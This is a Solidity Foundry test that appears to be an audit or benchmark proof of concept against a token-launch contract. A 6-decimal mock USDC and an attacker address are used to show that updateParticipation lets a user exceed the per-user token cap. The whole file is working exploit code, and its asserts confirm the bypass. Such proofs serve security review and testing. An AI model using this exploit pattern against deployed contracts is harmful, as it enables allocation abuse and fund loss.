// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {Launch} from "../../src/Launch.sol";
import {
    ParticipationRequest,
    UpdateParticipationRequest,
    LaunchGroupSettings,
    CurrencyConfig,
    LaunchGroupStatus,
    ParticipationInfo
} from "../../src/Types.sol";

contract Token6_231_L00_r1 is ERC20 {
    constructor() ERC20("USDC", "USDC") {}
    function decimals() public pure override returns (uint8) { return 6; }
    function mint(address to, uint256 amt) external { _mint(to, amt); }
}

contract Exploit_231_L00_r1 is ExhibitHarness {
    Token6_231_L00_r1 internal usdc;
    bytes32 internal constant GROUP = keccak256("usdc-group");
    bytes32 internal constant P1 = keccak256("p1");
    bytes32 internal constant P2 = keccak256("p2");
    bytes32 internal constant UID = keccak256("attacker");
    address internal attacker = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        usdc = new Token6_231_L00_r1();
        usdc.mint(attacker, 1_000_000e6);
        _attacker(attacker);
        _measureToken(address(usdc));
        _createGroup();
        _participateSmall();
        _updateOversized();
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e6, isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 1e18,
            maxTokenAmountPerUser: 3000e18,
            maxTokenAllocation: 1_000_000e18,
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP, address(usdc), cfg, s);
    }

    function _participateSmall() private {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: P1,
            userId: UID,
            userAddress: attacker,
            tokenAmount: 1e18,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(attacker);
        usdc.approve(address(launch), type(uint256).max);
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _updateOversized() private {
        UpdateParticipationRequest memory r = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: P1,
            newLaunchParticipationId: P2,
            userId: UID,
            userAddress: attacker,
            tokenAmount: 100_000e18,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.prank(attacker);
        launch.updateParticipation(r, sig);

        ParticipationInfo memory info = launch.getParticipationInfo(P2);
        assertEq(info.tokenAmount, 100_000e18, "update did not apply");
        assertGt(info.tokenAmount, 3000e18, "cap not bypassed");
    }
}
